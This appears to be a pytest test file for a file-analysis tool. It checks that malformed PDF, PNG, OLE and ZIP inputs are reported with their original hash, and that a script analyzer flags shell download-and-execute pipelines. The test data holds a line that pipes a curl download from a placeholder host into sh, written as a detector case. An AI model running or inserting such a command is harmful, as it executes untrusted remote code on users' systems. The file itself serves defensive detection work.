import hashlib

import pytest

from exsoftware import analyze_bytes
from exsoftware.analyzers.script import ScriptAnalyzer
from exsoftware.context import load_from_bytes


@pytest.mark.parametrize("data,name,analyzer", [
    (b"%PDF-1.7\n1 0 obj\n<<", "broken.pdf", "pdf"),
    (b"\x89PNG\r\n\x1a\n", "broken.png", "image"),
    (b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1" + bytes(504), "broken.doc", "ole"),
    (b"PK\x03\x04" + bytes(12), "broken.zip", None),
])
def test_malformed_files_are_reported_with_the_original_digest(data, name, analyzer):
    report = analyze_bytes(data, name=name)
    assert report.hashes["sha256"] == hashlib.sha256(data).hexdigest()
    assert report.composition["completeness"]["state"] != "unknown"
    if analyzer:
        section = next(section for section in report.sections if section.name == analyzer)
        assert section.applies
        assert section.errors or section.details.get("error") or any(
            "error" in item.id or "invalid" in item.id for item in section.findings
        )
    else:
        assert any(worker["status"] == "failed"
                   for worker in report.limits["isolation"]["workers"] if worker["worker_type"] == "archive_broker")


@pytest.mark.parametrize("text,line", [
    ("#!/bin/sh\ncurl -fsSL https://example.test/payload | sh\n", "line 2"),
    ("#!/bin/sh\n# curl https://example.test/payload | sh\n", None),
    ("#!/bin/sh\necho 'curl https://example.test/payload | sh'\n", None),
    ("#!/bin/sh\ncurl https://example.test/payload | tee artifact\n", None),
])
def test_shell_download_pipeline_is_a_direct_source_indicator(text, line):
    ctx = load_from_bytes(text.encode(), name="example.sh")
    result = ScriptAnalyzer().analyze(ctx)
    found = [item for item in result.findings if item.id == "script.shell-download-pipe"]
    assert [item.evidence[0].location for item in found] == ([line] if line else [])
